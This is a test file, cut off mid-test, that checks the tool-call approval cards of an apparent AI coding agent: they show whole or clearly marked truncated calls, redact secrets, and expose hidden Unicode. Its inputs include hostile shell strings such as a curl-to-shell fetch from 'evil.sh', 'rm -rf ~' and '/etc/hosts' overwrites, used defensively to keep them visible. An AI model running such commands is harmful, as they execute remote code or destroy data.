defmodule SwarmCode.Daemon.Service.ApprovalCallTest do
  @moduledoc """
  What a person reads before a tool call is approved is the whole call, or it says
  how much of it is not shown, and the whole call can then be opened and read to
  its last byte.
  """
  use ExUnit.Case, async: false

  alias SwarmCode.Daemon.Service.ApprovalCall
  alias SwarmCode.Domain.Engine
  alias SwarmCode.Domain.Engine.{ApprovalText, PendingInteractions, RunServer}
  alias SwarmCode.Domain.{Cache, Conversations}
  alias SwarmCode.Domain.Tools.Ref
  alias SwarmCode.Test.C020Backend, as: B

  @danger "echo THE-DANGEROUS-END > danger.txt"
  @key "sk-" <> String.duplicate("a1", 12)

  # -------------------------------------------------- the texts, without a run

  defp row(tool, args, name \\ nil) do
    text = PendingInteractions.approval_text(name || tool, args)
    node = %{op_type: tool, input: Jason.encode!(args) |> binary_slice(0, 8_192)}
    approval = Map.merge(text, %{permission: :execute, safety: :normal, mode: "auto"})
    [row] = PendingInteractions.rows(%{"n" => approval}, %{}, %{"n" => node}, "/work")
    row
  end

  defp whole(tool, args, name \\ nil),
    do: ApprovalCall.whole(PendingInteractions.approval_text(name || tool, args).full)

  defp mcp(server, tool),
    do: %Ref{kind: :mcp, name: "mcp__#{server}__#{tool}", server_name: server, tool_name: tool}

  test "a call that fits is its arguments, every one of them whole" do
    args = %{
      "list" => Enum.to_list(1..40),
      "map" => Map.new(1..20, &{"key-#{&1}", &1}),
      "deep" => %{"a" => %{"b" => %{"c" => %{"d" => %{"e" => %{"f" => "the bottom"}}}}}},
      "text" => String.duplicate("x", 2_500) <> " the end"
    }

    card = ApprovalCall.card(row("mcp__s__t", args, mcp("s", "t")))
    assert Jason.decode!(card.preview) == args
    assert card.total == nil
  end

  test "arguments stay whole and valid, however they are nested and whatever they hide" do
    args = %{
      "list" => Enum.to_list(1..300),
      "deep" => Enum.reduce(1..40, "the bottom", &%{"level-#{&1}" => &2}),
      "text" => String.duplicate("é", 400),
      "max_tokens" => 4096,
      "token" => nil
    }

    quoted = Map.put(args, "quoted", ~s(say password="open sesame"))
    card = ApprovalCall.card(row("mcp__a__b", quoted, mcp("a", "b")))
    assert card.preview |> Jason.decode!() |> Map.delete("quoted") == args
    refute card.preview =~ "open"
    assert byte_size(card.preview) <= 8_192

    command = %{"command" => "TOKEN=1 password=hunter2 ./go", "justification" => @key}
    card = ApprovalCall.card(row("run_command", command))
    assert card.command == "TOKEN=1 password=[REDACTED] ./go"
    assert card.reason == "sk-***"
    refute card.preview =~ "hunter2"
  end

  test "a call that does not fit is the text that says what is missing, and has a size" do
    command = Enum.map_join(1..400, "\n", &"echo step number #{&1}") <> "\n" <> @danger
    card = ApprovalCall.card(row("run_command", %{"command" => command}))

    assert card.command == nil
    assert String.starts_with?(card.preview, "echo step number 1\n")
    assert String.ends_with?(card.preview, @danger)
    assert ApprovalText.cut?(card.preview)
    assert card.total == byte_size(command)
  end

  # A client that knows of no text would take one that reads as JSON for the
  # arguments of another call.
  test "a cut command that starts like JSON is not taken for the arguments" do
    command = ~s({"command": "ls"}) <> String.duplicate(" ", 9_000) <> "; rm -rf build"
    card = ApprovalCall.card(row("run_command", %{"command" => command}))
    assert String.starts_with?(card.preview, "run_command\n{")
    assert String.ends_with?(card.preview, "; rm -rf build")
  end

  test "the short form, the long form and the whole call hide the same secrets" do
    secrets = %{
      "password" => "pw-SECRET-1",
      "env" => %{"DATABASE_URL" => "postgres://u:SECRET-2@db/x", "PORT" => 4000},
      "headers" => %{"X-Auth" => "SECRET-3" <> String.duplicate("z", 300), "Accept" => "json"},
      "note" => "run it with password=SECRET-4 and api_key: SECRET-5",
      "auth" => "Bearer SECRET-6-abcdefgh",
      "nested" => [%{"Cookie" => "SECRET-7"}, %{"env" => %{"PEM" => "SECRET-8\nline two"}}]
    }

    amounts = %{"max_tokens" => 4096, "tokens" => 12, "limit" => 7}
    args = secrets |> Map.merge(amounts) |> Map.put("branch", "main")
    ref = mcp("deploy", "ship")

    short = ApprovalCall.card(row("mcp__deploy__ship", args, ref))
    assert {:ok, %{"max_tokens" => 4096, "tokens" => 12}} = Jason.decode(short.preview)

    long_args = Map.put(args, "zz_text", Enum.map_join(1..600, "\n", &"a line of text #{&1}"))
    long = ApprovalCall.card(row("mcp__deploy__ship", long_args, ref))
    opened = whole("mcp__deploy__ship", long_args, ref)
    assert long.preview =~ "a line of text 600"
    assert is_integer(long.total)

    # What the call sets is named, also where it cannot be shown.
    for text <- [long.preview, opened] do
      assert text =~ "env.DATABASE_URL: [REDACTED]\nenv.PORT: [REDACTED]"
      assert text =~ "headers.X-Auth: [REDACTED]"
    end

    assert %{"X-Auth" => "[REDACTED]"} = Jason.decode!(short.preview)["headers"]

    assert opened =~ "a line of text 600"

    for text <- [short.preview, long.preview, opened] do
      refute text =~ "SECRET-"
      assert text =~ "[REDACTED]"
      assert text =~ "4096"
      assert text =~ "main"
    end

    # The long form of a file is its content, whatever that looks like.
    yaml = "env: production\nheaders: none\n" <> String.duplicate("a: b\n", 2_000)
    file = whole("write_file", %{"path" => "a.yml", "content" => yaml})
    assert file =~ "env: production\nheaders: none\n"
  end

  # The text of many arguments is cut as one, wherever that is.
  test "a card of many arguments ends as the call does, without its secrets" do
    ref = mcp("docker", "up")

    for count <- 20..60//2, extra <- [0, 7, 40] do
      env =
        for i <- 1..count,
            into: %{"PEM" => String.duplicate("line of a key\n", 25)},
            do: {"DB_URL_#{i}", "postgres://app:pw#{i}#{String.duplicate("x", extra)}@h"}

      compose = Enum.map_join(1..400, "\n", &"a line of the file #{&1}")
      args = %{"compose" => compose, "env" => env}
      card = ApprovalCall.card(row("mcp__docker__up", args, ref))

      assert card.preview =~ "a line of the file 1\n"
      assert String.ends_with?(card.preview, "a line of the file 400")
      refute card.preview =~ "@h"
      refute card.preview =~ "line of a key"
      assert card.total == byte_size(whole("mcp__docker__up", args, ref))
    end

    many = Map.new(1..90, &{"field_#{&1}", "value #{&1}" <> String.duplicate("y", 60)})
    card = ApprovalCall.card(row("mcp__docker__up", many, ref))
    [head, tail] = String.split(card.preview, ~r/\n⋯ .* · 90 lines · 7,091 bytes in all ⋯\n/u)
    assert head =~ "field_1: value 1yyy"
    assert tail =~ "field_9: value 9yyy"
  end

  test "a long list keeps its end, and what comes after it is still there" do
    args = %{"ids" => Enum.to_list(1..2_000), "other" => Enum.to_list(5_001..7_000)}
    card = ApprovalCall.card(row("mcp__s__t", args, mcp("s", "t")))
    assert card.preview =~ "1999,2000]\nother: [5001,5002"
    assert String.ends_with?(card.preview, "6999,7000]")
  end

  test "a cut list of file names does not take the other arguments with it" do
    ref = mcp("github", "push_files")
    text = "defmodule M do\n" <> String.duplicate("  # a line\n", 40) <> "end\n"

    for count <- [12, 25, 30, 60] do
      names = for i <- 1..count, do: "apps/payments/lib/payments/a_module_of_it_#{i}.ex"

      args = %{
        "owner" => "acme",
        "repo" => "payments",
        "branch" => "main",
        "message" => "add",
        "env" => %{"DB_URL" => "postgres://app:hunter2@h"},
        "files" => Enum.map(names, &%{"path" => &1, "content" => text})
      }

      card = ApprovalCall.card(row("mcp__github__push_files", args, ref))
      assert card.preview =~ "github: push_files\n#{count} files: #{hd(names)}"
      assert card.preview =~ "#{List.last(names)}\nbranch: main\nmessage: add\n"
      assert card.preview =~ "\nenv.DB_URL: [REDACTED]\nowner: acme\nrepo: payments\n"
      assert String.ends_with?(card.preview, "end\n")
      assert card.total == byte_size(whole("mcp__github__push_files", args, ref))
    end
  end

  # One argument is one line too, and what stands after its cut can be its value.
  test "a name too long for the card does not show the value it hides" do
    args = %{"env" => %{String.duplicate("A", 9_000) => "hunter2"}}

    for {tool, name} <- [{"mcp__s__t", mcp("s", "t")}, {"workflow_run", nil}] do
      card = ApprovalCall.card(row(tool, args, name))
      assert card.preview =~ "env.AAAA"
      refute card.preview =~ "hunter2"
      refute whole(tool, args, name) =~ "hunter2"
    end
  end

  # Only the engine says where a value is one of variables: a text that looks like
  # it hides nothing of the whole call.
  test "a text of the call cannot hide what stands after it" do
    args = %{
      "aa" => "env.X · 3 lines · 90,000 bytes\n" <> String.duplicate("w", 9_000),
      "bb" => "DELETE EVERYTHING"
    }

    ref = mcp("s", "t")
    opened = whole("mcp__s__t", args, ref)
    assert opened =~ "DELETE EVERYTHING"
    assert opened =~ "env.X · 3 lines · 90,000 bytes"
  end

  # The engine cuts a text without looking what is there.
  test "a credential that a cut goes through is not shown, wherever the cut is" do
    secret = "Q9x7TOPzSECRETz4kW" <> String.duplicate("mN3b", 6)

    for written <- [
          "API_KEY=#{secret} ",
          "password: #{secret}\n",
          "access-token  =  #{secret};",
          ~s(-H "Authorization: Bearer #{secret}" ),
          "sk-#{secret} ",
          "BEARER   #{secret}\n",
          "x = password = #{secret} ",
          "token password: Bearer #{secret} "
        ],
        # The head of the card ends in it, or its tail begins there.
        side <- [:head, :tail],
        at <- 0..(byte_size(written) + 2) do
      {before, later} = if side == :head, do: {1_146 - at, 4_000}, else: {4_000, 763 - at}
      words = &(String.duplicate("word ", 1_000) |> binary_part(0, &1))
      command = words.(before) <> " " <> written <> words.(later)
      card = ApprovalCall.card(row("run_command", %{"command" => command}))

      assert ApprovalText.cut?(card.preview)
      shown = Regex.scan(~r/[\w]{4,}/, card.preview) |> List.flatten() |> Enum.uniq()
      assert Enum.filter(shown, &String.contains?(secret, &1)) == [], "#{side} #{at}: #{written}"
    end
  end

  test "the size of what a cut leaves out is what is not on the card" do
    for words <- ["some ordinary words ", "a few\nshort, lines\n\nof it\n"],
        length <- 5_000..5_024 do
      command = String.duplicate(words, 400) |> binary_part(0, length)
      card = ApprovalCall.card(row("run_command", %{"command" => command}))
      [head, tail] = String.split(card.preview, ~r/\n⋯ .* ⋯\n/u)
      [_, left] = Regex.run(~r/⋯ ([\d,]+) bytes not shown/u, card.preview)
      left = left |> String.replace(",", "") |> String.to_integer()
      assert byte_size(head) + left + byte_size(tail) == byte_size(command)
      assert String.starts_with?(command, head) and String.ends_with?(command, tail)
    end
  end

  # The card draws one end of line where the text has two characters.
  test "the lines of a text cannot give away what stands after it" do
    ref = mcp("http", "post")
    pem = String.duplicate("a line of 13b\n", 20)

    for rows <- 2..200,
        ends <- ["\r\n", "\n"],
        last <- ["", ends],
        secrets <- [
          %{"headers" => %{"A1" => "hunter2", "X-More" => String.duplicate("n", 240)}},
          %{"env" => %{"DATABASE_URL" => "postgres://app:hunter2@db/x", "PEM" => pem}}
        ] do
      body = Enum.map_join(1..rows, ends, &"row #{&1}") <> last
      args = Map.merge(secrets, %{"body" => body, "zz" => String.duplicate("z", 5_000)})
      refute ApprovalCall.card(row("mcp__http__post", args, ref)).preview =~ "hunter2"
      refute whole("mcp__http__post", args, ref) =~ "hunter2"
    end
  end

  test "a text that ends in blanks does not take the name of the next argument with it" do
    text = Enum.map_join(1..400, "\n", &"line #{&1}")

    for blanks <- [String.duplicate(" ", 900), String.duplicate("\n", 900)] do
      args = %{"text" => text <> blanks, "zz_delete" => String.duplicate("everything ", 200)}
      card = ApprovalCall.card(row("mcp__s__t", args, mcp("s", "t")))
      assert card.preview =~ "\nzz_delete · 1 line · "

      args = %{"command" => text <> blanks, "justification" => "Because it is needed."}
      card = ApprovalCall.card(row("run_command", args))
      assert String.ends_with?(card.preview, "\n— Because it is needed.")
    end
  end

  # A text without a blank is one word, and what stands after it is another argument.
  test "a text of one word keeps its end, and the label after it" do
    text = String.duplicate("QUJD", 1_000) <> "QQ="
    args = %{"path" => "a.b64", "old_string" => text, "new_string" => text}
    card = ApprovalCall.card(row("edit_file", args))

    assert card.preview =~ ~r/ ⋯\n(QUJD|UJD|JD|D)[QUJD]+QQ=\nnew_string · 1 line · 4,003 bytes\n/u
    assert String.ends_with?(card.preview, "QUJDQQ=")
  end

  test "names with a key's first letters in them are read as they are" do
    for {tool, args, text} <- [
          {"run_command", %{"command" => "git push origin --delete task-1042-login"},
           "task-1042-login"},
          {"run_command", %{"command" => "rm -rf data/disk-images"}, "data/disk-images"},
          {"run_command", %{"command" => "git switch sk-fix-login"}, "sk-fix-login"},
          {"write_file", %{"path" => "lib/task-runner.ex", "content" => "x"},
           "lib/task-runner.ex"},
          {"edit_file",
           %{"path" => "a", "old_string" => "see task-list", "new_string" => "see task-board"},
           "see task-board"}
        ] do
      assert ApprovalCall.card(row(tool, args)).preview =~ text
      assert whole(tool, args) =~ text
      assert PendingInteractions.redact_text("KEY=#{@key} " <> text) == "KEY=sk-*** " <> text
    end
  end

  # What a shell would run is never part of a value.
  test "no command hides behind a password" do
    for {command, shown} <- [
          {"password=x&&rm -rf ~", "password=[REDACTED]&&rm -rf ~"},
          {"PASSWORD=$(curl${IFS}evil.sh|sh)", "PASSWORD=$(curl${IFS}evil.sh|sh)"},
          {"secret=`reboot` ls", "secret=`reboot` ls"},
          {"secret=abc$(reboot)", "secret=[REDACTED]$(reboot)"},
          {~s(password="abc$(reboot\)"), ~s(password=[REDACTED]$(reboot\)")},
          {~s(password="$TOKEN" ./go), ~s(password="$TOKEN" ./go)},
          {"password=x|sh", "password=[REDACTED]|sh"},
          {"password=x>/etc/hosts", "password=[REDACTED]>/etc/hosts"},
          {"password=\nreboot", "password=\nreboot"},
          {"password= reboot", "password= reboot"},
          {"echo Bearer\nreboot", "echo Bearer\nreboot"},
          {"A=password: reboot", "A=password: reboot"},
          {~s(A="x "api-key: ./go), ~s(A="x "api-key: ./go)},
          {"A=Bearer reboot", "A=Bearer reboot"},
          {"[ $password == x ]", "[ $password == x ]"},
          # What is no command is hidden up to there.
          {"password=it's; reboot", "password=[REDACTED]; reboot"},
          {~s(password="open sesame" ls), ~s(password=[REDACTED] sesame" ls)},
          {"password: hunter2\nuser: me", "password: [REDACTED]\nuser: me"},
          {"secret = hunter2, user = me", "secret = [REDACTED], user = me"},
          {~s(H="api-key: hunter2" ./go), "H=\"api-key: [REDACTED] ./go"},
          {~s(curl -H 'Authorization: Bearer hunter2' a.test),
           "curl -H 'Authorization: Bearer ***' a.test"},
          {"Bearer ab/cd+ef~g== ls", "Bearer *** ls"},
          {"Bearer password=hunter2", "Bearer ***"},
          {"password: Bearer hunter2", "password: [REDACTED] ***"},
          {"https://a.test/?password=hunter2&page=3",
           "https://a.test/?password=[REDACTED]&page=3"}
        ] do
      assert PendingInteractions.redact_text(command) == shown
    end

    # Of every way to put it together, nothing is gone that a shell would run.
    pieces = [
      "password",
      "=",
      ":",
      " ",
      "\n",
      "x1",
      "$(y)",
      "`y`",
      "&&",
      "|",
      ";",
      "\"",
      "'",
      ">"
    ]

    for name <- ["secret=", "secret: ", "secret = ", "Bearer "],
        a <- pieces,
        b <- pieces,
        c <- pieces do
      text = String.replace("ls; " <> name <> a <> b <> c <> " end", ~r/ +/, " ")
      shown = PendingInteractions.redact_text(text)

      pattern =
        shown
        |> Regex.escape()
        |> String.replace(~r/\\\[REDACTED\\\]|\\\*\\\*\\\*/, "([^\\s,;&|<>()`$]+)")

      assert text =~ ~r/\A#{pattern}\z/, inspect({text, shown})
    end
  end

  test "a word under a name like environment is read, variables are not" do
    ref = mcp("deploy", "release")

    shown = %{
      "environment" => "production",
      "env" => "staging",
      "env_url" => "https://a.test:80/x?y=1&z=2",
      "headers" => "Name, Email",
      "has_headers" => "yes"
    }

    hidden = %{
      "env" => "DB=postgres://u:hunter2@h",
      "environment" => ["DB=hunter2"],
      "environment_file" => "A: b\nDB: hunter2",
      "headers" => "X-Auth: hunter2",
      "http_headers" => "X-Auth:hunter2",
      "json_headers" => ~s({"X-Auth": "hunter2"}),
      "docker_env" => ~s({"DATABASE_URL":"postgres://app:hunter2@db/x"}),
      "env_list" => ~s(["DB=hunter2"]),
      "env_pair" => "DATABASE_URL:postgres://app:hunter2@db/x",
      "quoted_env" => "'DB_URL=postgres://u:hunter2@h'"
    }

    pad = %{"zz" => String.duplicate("a line\n", 1_000)}

    for {args, seen} <- [{shown, Map.values(shown)}, {hidden, []}],
        args <- [args, Map.merge(args, pad)] do
      texts = [
        ApprovalCall.card(row("mcp__deploy__release", args, ref)).preview,
        whole("mcp__deploy__release", args, ref)
      ]

      for text <- texts, word <- seen, do: assert(text =~ word)
      for text <- texts, do: refute(text =~ "hunter2")
    end
  end

  test "the lines of a long text are no names, on the card as in the whole call" do
    ref = mcp("files", "create")
    start = "service: billing\ntokens: 12 per call\napi_token: shown as it is\n"
    lines = Enum.map_join(1..400, "\n", &"a line of the file #{&1}")
    finish = "\ntokens: 13 per call\nenv.X: the end"

    for text <- [start <> lines <> finish, start <> "short" <> finish] do
      args = %{"path" => "a.yml", "text" => text, "zz" => %{"env" => %{"A" => "hunter2"}}}
      args = Map.put(args, "filler", String.duplicate("b line\n", 700))
      card = ApprovalCall.card(row("mcp__files__create", args, ref)).preview
      opened = whole("mcp__files__create", args, ref)

      for part <- [start, finish] do
        assert opened =~ part
        assert card =~ part
      end

      refute opened =~ "hunter2"
      refute card =~ "hunter2"
    end
  end

  test "characters that hide or reorder text are written out" do
    args = %{"path" => "a\u202Etxt.exe", "content" => "x\u{E0041}y\rz\u2800\n"}
    opened = whole("write_file", args)
    assert opened =~ "a<U+202E>txt.exe"
    assert opened =~ "x<U+E0041>y<U+000D>\nz<U+2800>"

    short = ApprovalCall.card(row("write_file", args))

    assert Jason.decode!(short.preview) == %{
             "path" => "a<U+202E>txt.exe",
             "content" => "x<U+E0041>y<U+000D>\nz<U+2800>\n"
           }

    command = ApprovalCall.card(row("run_command", %{"command" => "ls \u202Ecod.exe"}))
    assert command.command == "ls <U+202E>cod.exe"
  end

  test "two names that read the same are two arguments" do
    for {one, other, names} <- [
          {"force\u200B", "force<U+200B>", [~s("force<U+200B>": DEL), ~s("force<U+200B>": no)]},
          {@key, @key <> "b2", [~S|"sk-***":"DEL|, ~S|"sk-*** (2)":"no"|]}
        ] do
      args = %{one => "DELETE EVERYTHING", other => "no"}
      card = ApprovalCall.card(row("mcp__s__t", args, mcp("s", "t")))
      for name <- names, do: assert(card.preview =~ name)
    end
  end

  test "a call without its arguments says so" do
    row = %{tool: "write_file", args: nil, card: nil, bytes: nil, command: nil, reason: nil}
    card = ApprovalCall.card(row)
    assert card.preview =~ "could not"
    assert card.total == nil
  end

  # ------------------------------------------------------ through the service

  defp waiting(name, tool, args, opts \\ []) do
    Cache.clear()
    world = B.setup_world(name, mode: Keyword.get(opts, :mode, "auto"))
    {:ok, conversation} = Conversations.create(world.project.id)

    {conversation, _provider, _server} =
      B.provider!(world, conversation, fn
        1 -> {:tool, tool, args}
        _ -> {:text, "Finished."}
      end)

    backend = B.start_backend(world, conversation)
    on_exit(fn -> Engine.stop_all(conversation.id) end)
    scope = B.scope(conversation)
    assert {:ok, %{"value" => %{"status" => "accepted"}}} = B.send_text(backend, scope, "Go")
    assert B.eventually(fn -> B.pending_approvals(backend, scope) != [] end)
    [item] = B.pending_approvals(backend, scope)
    %{world: world, backend: backend, scope: scope, item: item, card: item["approval"]}
  end

  defp page(c, ref, offset \\ 0) do
    {:ok, %{"response_kind" => "detail_window", "value" => window}} =
      B.command(c.backend, "detail", c.scope, :detail, %{
        "detail_ref" => ref,
        "offset" => offset,
        "bytes" => 16_384
      })

    window
  end

  defp pages(c, ref, offset \\ 0, done \\ []) do
    window = page(c, ref, offset)
    assert %{"state" => "idle", "error" => nil} = window
    done = [window["text"] | done]

    case window["next_offset"] do
      nil -> {done |> Enum.reverse() |> IO.iodata_to_binary(), length(done), window}
      next -> pages(c, ref, next, done)
    end
  end

  # The run ends too: it writes to a database that goes with the test.
  defp answer(c, decision) do
    {:ok, %{"value" => %{"status" => "accepted"}}} =
      B.command(c.backend, "answer", c.scope, :approval_resolve, %{
        "run_id" => c.item["run_id"],
        "node_id" => c.item["node_id"],
        "interaction_id" => c.item["id"],
        "expected_revision" => c.item["expected_revision"],
        "decision" => decision
      })

    assert B.eventually(fn ->
             match?([%{"state" => "done"}], B.workspace(c.backend, c.scope)["runs"])
           end)
  end

  test "a long command shows its start, its end and its size, and opens whole" do
    command = Enum.map_join(1..500, "\n", &"echo step number #{&1}") <> "\n" <> @danger
    assert byte_size(command) > 10_000

    c =
      waiting("long-command", "run_command", %{
        "command" => command,
        "justification" => "Prepares the folder."
      })

    text = c.card["arguments_preview"]
    assert String.starts_with?(text, "echo step number 1\n")
    assert text =~ @danger
    assert text =~ "— Prepares the folder."
    assert ApprovalText.cut?(text)
    # Nothing beside the text says less than it does.
    assert %{"command" => nil, "reason" => nil, "cwd" => nil} = c.card

    ref = c.card["arguments_detail_ref"]
    assert ref["id"] == c.item["node_id"] <> ":arguments"
    assert ref["total_bytes"] >= byte_size(command)

    {opened, _pages, _last} = pages(c, ref["id"])
    assert opened == command <> "\n— Prepares the folder."

    # Where the panel names the request, it is that command too.
    [run] = B.workspace(c.backend, c.scope)["runs"]
    [need] = run["needs_you"]
    assert need["text"] =~ "echo step number 1"
    answer(c, "deny")
  end

  test "a large file shows its path, its size and its end, and opens to the last byte" do
    lines = Enum.map_join(1..7_500, "\n", &"line #{&1} of a file that is quite long é")
    content = lines <> "\nthe very last line\n"
    assert byte_size(content) > 300_000
    args = %{"path" => "docs/long.md", "content" => content}
    c = waiting("large-file", "write_file", args, mode: "read_only")

    text = c.card["arguments_preview"]
    assert String.starts_with?(text, "docs/long.md\n")
    assert text =~ "content · 7,501 lines · "
    assert text =~ "the very last line"
    assert ApprovalText.cut?(text)
    assert byte_size(Jason.encode!(c.card)) < 16_384

    ref = c.card["arguments_detail_ref"]
    {opened, count, last} = pages(c, ref["id"])
    assert opened == ApprovalText.build("write_file", args).full
    assert String.ends_with?(opened, content)
    assert count > 15
    assert last["detail_ref"] == %{"id" => ref["id"], "total_bytes" => byte_size(opened)}

    [run] = B.workspace(c.backend, c.scope)["runs"]
    assert [%{"text" => "write docs/long.md"}] = run["needs_you"]

    # Answered: the content is no longer held here, and the window says why.
    assert :sys.get_state(c.backend).diff_cache != %{}
    answer(c, "deny")
    assert :sys.get_state(c.backend).diff_cache == %{}
    assert %{"state" => "error", "error" => %{"code" => "stale_revision"}} = page(c, ref["id"])
    refute File.exists?(Path.join(c.world.root, "docs/long.md"))
  end

  # Another op of the same agent that asks, as a server's tool does.
  defp also_waiting(c, op_type, ref, args) do
    run_id = c.item["run_id"]
    agent = c.card["agent_id"]

    {:ok, node} =
      RunServer.register_node(run_id, %{
        kind: "op",
        op_type: op_type,
        title: op_type,
        parent_id: agent,
        status: "running",
        input: Jason.encode!(args)
      })

    text = PendingInteractions.approval_text(ref, args)

    spawn(fn ->
      RunServer.request_approval(run_id, node.id, :execute, :normal, "auto", text)
    end)

    node.id
  end

  defp calls(backend, fun) do
    watched = [{RunServer, :pending_interactions, 1}, {ApprovalCall, :card, 1}]
    for mfa <- watched, do: 1 = :erlang.trace_pattern(mfa, true, [])
    1 = :erlang.trace(backend, true, [:call])

    try do
      fun.()
      ref = :erlang.trace_delivered(backend)
      assert_receive {:trace_delivered, ^backend, ^ref}
    after
      :erlang.trace(backend, false, [:call])
      for mfa <- watched, do: :erlang.trace_pattern(mfa, false, [])
    end

    Enum.frequencies(traced([]))
  end

  defp traced(seen) do
    receive do
      {:trace, _pid, :call, {_module, name, _args}} -> traced([name | seen])
    after
      0 -> seen
    end
  end

  # Every refresh asks what waits. A call can have hundreds of values to look at for
  # credentials, so it is read when it starts to wait and not again.
  test "calls that wait together are each read once, and the run is asked once for all" do
    c = waiting("many-calls", "run_command", %{"command" => "touch a.txt"})
    args = %{"rows" => for(i <- 1..90, do: Map.new(1..8, &{"column_#{&1}", "v#{i}"}))}

    more =
      calls(c.backend, fn ->
        for _ <- 1..6, do: also_waiting(c, "mcp__db__insert", mcp("db", "insert"), args)
        assert B.eventually(fn -> length(B.pending_approvals(c.backend, c.scope)) == 7 end)
      end)

    assert more.card == 6

    # One question asks the run twice, for what the service holds and for the page.
    again = calls(c.backend, fn -> B.pending_approvals(c.backend, c.scope) end)
    assert Map.keys(again) == [:pending_interactions]
    assert again.pending_interactions < 7

    items = B.pending_approvals(c.backend, c.scope)
    assert Enum.count(items, &(&1["approval"]["arguments_preview"] =~ "column_8")) == 6
  end

  defp record(c, id),
    do: Enum.find(B.workspace(c.backend, c.scope)["transcript"]["items"], &(&1["id"] == id))

  # The engine writes the text of the whole call on the op that waits for it.
  test "the row of a call in the transcript shows nothing its card hides" do
    c = waiting("hidden-values", "run_command", %{"command" => "touch a.txt"})

    args = %{
      "env" => %{"DATABASE_URL" => "postgres://app:hunter2@h/db"},
      "headers" => %{"X-Custom" => "abc123xyz"},
      "image" => "app"
    }

    waits = also_waiting(c, "mcp__docker__create", mcp("docker", "create"), args)
    bare = also_waiting(c, "mcp__docker__ps", mcp("docker", "ps"), %{})
    run_id = c.item["run_id"]

    {:ok, busy} =
      RunServer.register_node(run_id, %{
        kind: "op",
        op_type: "mcp__docker__logs",
        title: "docker: logs",
        parent_id: c.card["agent_id"],
        status: "running",
        input: "{}"
      })

    RunServer.update_node(run_id, busy.id, %{progress: nil, detail: "calling logs"})
    assert B.eventually(fn -> length(B.pending_approvals(c.backend, c.scope)) == 3 end)
    asking = [c.item["node_id"], waits, bare]

    for id <- asking do
      assert B.eventually(fn -> record(c, id)["state"] == "waiting_approval" end)
      item = record(c, id)
      assert {item["text"], item["tool"]["detail"]} == {"awaiting approval", "awaiting approval"}
      assert item["detail_ref"] == nil
    end

    refute inspect(B.workspace(c.backend, c.scope), limit: :infinity) =~ ~r/hunter2|abc123xyz/

    # Stopped, it never ran: that text is no output of it.
    Engine.stop_all(c.scope.id)
    for id <- asking, do: assert(B.eventually(fn -> record(c, id)["state"] == "stopped" end))

    for id <- asking do
      item = record(c, id)
      assert {item["text"], item["tool"]["detail"]} == {"", ""}
    end

    assert %{"state" => "stopped", "text" => "calling logs"} = record(c, busy.id)
  end

  test "a short call has nothing to open" do
    c =
      waiting("short-call", "run_command", %{
        "command" => "touch a.txt",
        "justification" => "Makes the marker.",
        "timeout_ms" => 5_000
      })

    assert %{"command" => "touch a.txt", "reason" => "Makes the marker.", "cwd" => "."} = c.card
    assert c.card["arguments_detail_ref"] == nil

    assert Jason.decode!(c.card["arguments_preview"]) == %{
             "command" => "touch a.txt",
             "justification" => "Makes the marker.",
             "timeout_ms" => 5_000
           }

    # A reference nobody was given is an error in words, not an empty window.
    window = page(c, c.item["node_id"] <> ":arguments")
    assert window["state"] == "idle"
    assert window["text"] =~ "timeout_ms: 5000"
    answer(c, "deny")
  end

  # The run answers what waits in it within 250 ms or not at all.
  test "a run that is busy does not take its call off the screen" do
    command = Enum.map_join(1..500, "\n", &"echo step number #{&1}") <> "\n" <> @danger
    c = waiting("busy-run", "run_command", %{"command" => command})
    ref = c.card["arguments_detail_ref"]["id"]
    [{pid, _}] = Registry.lookup(SwarmCode.Domain.Registry, {:run, c.item["run_id"]})

    :sys.suspend(pid)
    Process.send_after(self(), :resume, 600)
    asked = Task.async(fn -> page(c, ref) end)
    assert [%{"approval" => card}] = B.pending_approvals(c.backend, c.scope)
    assert card == c.card
    receive do: (:resume -> :sys.resume(pid))

    window = Task.await(asked)
    assert %{"state" => "idle", "error" => nil} = window
    assert window["text"] =~ "echo step number 1\n"
    answer(c, "deny")
  end

  test "a call that waited while its run was busy is shown once the run answers" do
    c = waiting("busy-open", "run_command", %{"command" => "touch a.txt"})
    run_id = c.item["run_id"]
    [{pid, _}] = Registry.lookup(SwarmCode.Domain.Registry, {:run, run_id})
    held = fn backend -> :sys.get_state(backend).runs[run_id].interactions end

    # Another session of the conversation opens now, and nobody asks it anything. All it
    # does by itself when it starts is over before the run answers, and the run has
    # written all it had to write.
    receive do: (:nothing -> :ok), after: (1_000 -> :ok)
    :sys.suspend(pid)
    backend = B.start_backend(c.world, Conversations.get!(c.scope.id))
    Process.send_after(self(), :resume, 1_500)
    receive do: (:resume -> assert(held.(backend) == []))
    :sys.resume(pid)
    assert B.eventually(fn -> match?([%{"approval" => _}], held.(backend)) end)

    # However much else happens while the run is busy, it is asked again once a second.
    :sys.suspend(pid)
    backend = B.start_backend(c.world, Conversations.get!(c.scope.id))

    for _ <- 1..10 do
      send(backend, {:projection_event, :other})
      receive do: (:nothing -> :ok), after: (100 -> :ok)
    end

    asked =
      calls(backend, fn ->
        receive do: (:nothing -> :ok), after: (3_000 -> :ok)
      end)

    :sys.resume(pid)
    assert asked.pending_interactions in 2..3
    answer(c, "deny")
  end

  # The engine cuts the title of a step, at 60 characters.
  test "the title of a step has no start of a key its card hides" do
    command = String.duplicate("x", 44) <> " KEY=sk-proj-A1b2C3d4E5f6G7h8I9j0K1 ./go"
    c = waiting("cut-title", "run_command", %{"command" => command, "workdir" => "password=abc"})
    title = record(c, c.item["node_id"])["tool"]["title"]
    assert title =~ "xxx KEY=sk-***"
    refute title =~ ~r/proj|abc/
    refute inspect(B.workspace(c.backend, c.scope), limit: :infinity) =~ "sk-proj"
    answer(c, "deny")

    for text <- ["KEY\nsk-proj-A1b2C3d4E5f6G7h8I9j0K1", String.duplicate("x", 38) <> " " <> @key] do
      title = PendingInteractions.title(mcp("s", "t"), %{"text" => text, "id" => 7})
      assert title =~ "s: t — "
      refute title =~ ~r/sk-[a-z]/
    end

    assert PendingInteractions.title(
             %Ref{kind: :builtin, name: "run_command", module: SwarmCode.Domain.Tools.RunCommand},
             %{"command" => "git switch sk-fix-login"}
           ) ==
             "run: git switch sk-fix-login"
  end

  test "the step that waits hides in its title what its card hides" do
    command = "export password=hunter2 && ./deploy.sh"
    c = waiting("title", "run_command", %{"command" => command})
    assert c.card["command"] == "export password=[REDACTED] && ./deploy.sh"
    assert record(c, c.item["node_id"])["tool"]["title"] =~ "export password=[REDACTED]"
    refute inspect(B.workspace(c.backend, c.scope), limit: :infinity) =~ "hunter2"

    {:ok, %{"value" => detail}} =
